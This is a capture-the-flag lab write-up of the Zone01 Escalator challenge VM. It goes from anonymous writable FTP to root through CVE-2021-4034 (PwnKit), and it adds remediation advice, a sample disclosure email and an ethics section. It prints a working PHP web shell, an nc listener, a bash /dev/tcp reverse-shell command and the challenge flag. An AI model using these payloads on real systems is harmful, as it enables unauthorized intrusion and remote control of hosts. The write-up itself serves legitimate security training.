# Escalator — Privilege Escalation Challenge

Educational, authorized penetration test of the Zone01 **Escalator** challenge VM ("01-Local"), performed entirely inside an isolated local lab (VirtualBox, Host-only networking). This document contains the walkthrough, remediation guidance, a vulnerability report email, and an ethical hacking discussion, as required by the project.

---

## Environment

| | |
|---|---|
| **Attacker** | Kali Linux (VirtualBox VM) |
| **Target** | "01-Local" challenge VM — Ubuntu 16.04.7 LTS |
| **Target IP** | `192.168.56.4` |
| **Network** | VirtualBox **Host-Only** adapter (`vboxnet0`, `192.168.56.0/24`) — no NAT used for the target |
| **Integrity** | OVA SHA1 verified (`f3422f3364fd38e8183740f8f57fa951d3f6e0bf`) before import |
| **Safety** | Clean snapshot (`clean-baseline`) taken before any testing |

---

## Walkthrough

### 1. IP Discovery
Both VMs on the same Host-Only network. Located the target with a ping sweep:

```bash
nmap -sn 192.168.56.0/24
```

Result: `192.168.56.4`, confirmed by matching its MAC address (`08:00:27:86:0D:3D`) to the target VM's network settings (distinct from the host-only gateway `.1`, the VirtualBox DHCP service `.2`, and the attacker `.3`/`.5`).

### 2. Port / Service Enumeration

```bash
nmap -sC -sV -p- 192.168.56.4
```

| Port | Service | Version |
|------|---------|---------|
| 21/tcp | FTP | ProFTPD — **anonymous login allowed** |
| 22/tcp | SSH | OpenSSH 7.2p2 Ubuntu |
| 80/tcp | HTTP | Apache 2.4.18 (Ubuntu), page title "Local#1" |

### 3. FTP Enumeration
Anonymous login was permitted and exposed two files:

```bash
ftp 192.168.56.4      # user: anonymous, password: (blank)
#   get life.c
#   get template.html
```

Both are decoys (`life.c` is a joke program; `template.html` matches the web homepage). Critically, the FTP session also had **write access**, confirmed with a harmless test upload:

```bash
echo "test" > test.txt
ftp 192.168.56.4
#   put test.txt      # 226 Transfer complete -> writable
```

### 4. Web Enumeration

```bash
gobuster dir -u http://192.168.56.4/ -w /usr/share/wordlists/dirb/common.txt
```

Found a directory-listing-enabled path `/files/` containing the **same two files** as the FTP root. This confirmed that the Apache `/files/` directory and the FTP root are the **same folder on disk**.

### 5. Initial Foothold — Web Shell via FTP Upload (RCE as `www-data`)
Because the FTP root is writable **and** directly served over HTTP, a minimal PHP web shell was uploaded via FTP:

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
ftp 192.168.56.4
#   put shell.php
```

Triggered over HTTP:

```
http://192.168.56.4/files/shell.php?cmd=id
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This confirmed **remote code execution** as `www-data`. Upgraded to an interactive reverse shell:

```bash
# listener on Kali
nc -lvnp 4444

# trigger via the web shell (KALI_IP = 192.168.56.5)
curl -G "http://192.168.56.4/files/shell.php" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/192.168.56.5/4444 0>&1'"
```

### 6. Privilege Escalation — CVE-2021-4034 (PwnKit)
Enumerated SUID-root binaries as `www-data`:

```bash
find / -perm -4000 -type f 2>/dev/null
```

This revealed `/usr/bin/pkexec`. Version check:

```bash
pkexec --version      # pkexec version 0.105
```

Version `0.105` predates the January 2022 patch for **CVE-2021-4034 ("PwnKit")** — a local privilege-escalation flaw in Polkit's `pkexec`. The vulnerability was exploited using the public proof-of-concept (`github.com/ly4k/PwnKit`), run from the `www-data` shell, which spawned a root shell.

### 7. Proof of Root Access

cat /root/root.txt
  /$$$$$$    /$$     
 /$$$_  $$ /$$$$    
| $$$$\ $$|_  $$     
| $$ $$ $$  | $$    
| $$\ $$$$  | $$    
| $$ \ $$$  | $$    
|  $$$$$$/ /$$$$$$  
 \______/ |______/                                                                           
                                                                           
                                                                           
 /$$                                     /$$   /$$ /$$     /$$             
| $$                                    | $$  / $$/ $$   /$$$$             
| $$        /$$$$$$   /$$$$$$$  /$$$$$$ | $$ /$$$$$$$$$$|_  $$             
| $$       /$$__  $$ /$$_____/ |____  $$| $$|   $$  $$_/  | $$             
| $$      | $$  \ $$| $$        /$$$$$$$| $$ /$$$$$$$$$$  | $$             
| $$      | $$  | $$| $$       /$$__  $$| $$|_  $$  $$_/  | $$             
| $$$$$$$$|  $$$$$$/|  $$$$$$$|  $$$$$$$| $$  | $$| $$   /$$$$$$           
|________/ \______/  \_______/ \_______/|__/  |__/|__/  |______/           
                                                                           
                                                                           
                                                                                                                                                     
Congratulations, You have successfully completed the challenge!
Flag: 01Talent@nokOpA3eToFrU8r5sW1dipe2aky




![Root shell and flag](./proof.png)

---

## Remediation

### Vulnerability 1 — Anonymous, writable FTP root shared with the web document root
- Disable anonymous FTP unless explicitly required (ProFTPD: remove/disable the `<Anonymous>` block).
- If anonymous FTP is required, make it **read-only** (`<Limit WRITE> DenyAll </Limit>`).
- **Never** share the FTP root with a web-served directory. Keep upload folders and web roots physically separate.
- Disable Apache directory indexing (`Options -Indexes`).
- Disallow execution of uploaded scripts (e.g. deny `.php` execution in upload paths via Apache config/`.htaccess`).

### Vulnerability 2 — CVE-2021-4034 (PwnKit)
- Patch `policykit-1` / `pkexec` to a version released after 25 January 2022.
- Maintain routine patching (`apt update && apt upgrade`) for all SUID system binaries.
- Audit SUID binaries regularly (`find / -perm -4000`) and remove the SUID bit where it isn't needed (principle of least privilege).
- Monitor for unexpected child processes spawned by `pkexec` (auditd / EDR).

---

## Vulnerability Report Email

---

**To:** security@athenszone01.com
**Subject:** Security Vulnerability Report: Privilege Escalation in Escalator Challenge VM

**Dear Security Team,**

I am writing to report security vulnerabilities identified during an authorized, educational penetration-testing exercise against the "Escalator Challenge VM" environment.

**Summary**
Two chained vulnerabilities allow a remote, unauthenticated attacker to gain full root access:
1. The FTP service allows **anonymous login with write access** to a directory that is also directly served by the web server, enabling an attacker to upload and execute arbitrary server-side code.
2. The system runs an **outdated `policykit-1`**, vulnerable to the publicly disclosed local privilege-escalation flaw **CVE-2021-4034 ("PwnKit")**, allowing the resulting low-privileged web-server user to escalate to root.

**Steps to Reproduce**
1. Connect to the FTP service anonymously: `ftp 192.168.56.4` (username `anonymous`, any/blank password).
2. Upload a PHP file containing `<?php system($_GET['cmd']); ?>` to the FTP root.
3. Confirm it executes via the web server at `http://192.168.56.4/files/<file>.php?cmd=id`, returning output as the `www-data` user.
4. Obtain an interactive reverse shell as `www-data` using the same code-execution capability.
5. Confirm `/usr/bin/pkexec` is present, SUID-root, and that `pkexec`/`policykit-1` is version `0.105` (pre-patch for CVE-2021-4034).
6. Run the public CVE-2021-4034 proof-of-concept from the `www-data` shell, which spawns a root shell.
7. Confirm root with `id` (`uid=0(root)`) and read `/root/root.txt`.

**Impact**
Combined, these issues allow full, unauthenticated remote compromise of the host — no credentials required at any stage. An attacker gains complete control (root): read/modify/delete any data, install persistence, and pivot to other systems.

**Proof of Root Access**
Root shell obtained; flag retrieved from `/root/root.txt`: `<<< PASTE YOUR FLAG HERE >>>`
*(See attached screenshot showing the `uid=0(root)` prompt and flag contents.)*

Please reach out for any further detail or clarification.

**Best regards,**
Andy

---

## Ethical Hacking Report

**Authorization.** This assessment was performed exclusively against a purpose-built, locally hosted challenge VM provided explicitly for educational penetration-testing practice. No production systems, third-party infrastructure, or systems outside the isolated host-only lab network were accessed or scanned. Proper authorization is a non-negotiable prerequisite for any security testing — without it, the same techniques constitute unauthorized computer access, which is illegal in most jurisdictions (e.g. the U.S. Computer Fraud and Abuse Act, the UK Computer Misuse Act, and equivalents elsewhere).

**Legal and ethical boundaries.** Testing was scoped strictly to the target VM's IP on an isolated host-only network with no path to production systems or the internet. The techniques used (network scanning, anonymous-service abuse, web-shell upload, public CVE exploitation) mirror real attacker methodology but were applied only within this authorized, contained scope. No data was exfiltrated, no destructive actions were taken, and files created during testing (e.g. the uploaded web shell and test files) were removed afterwards.

**Responsible disclosure.** In a real engagement, findings would be reported privately to the system owner (as modeled in the report email above) with enough technical detail to reproduce and fix each issue — but without publishing exploit specifics until a fix is available and deployed (coordinated disclosure). The report separates *what* the vulnerability is and its *impact* (summary) from the exact *Steps to Reproduce*, so the sensitive detail reaches only the owner and their engineers. Any proof-of-concept code or credentials discovered during testing should be treated as sensitive and disposed of per the terms of authorization.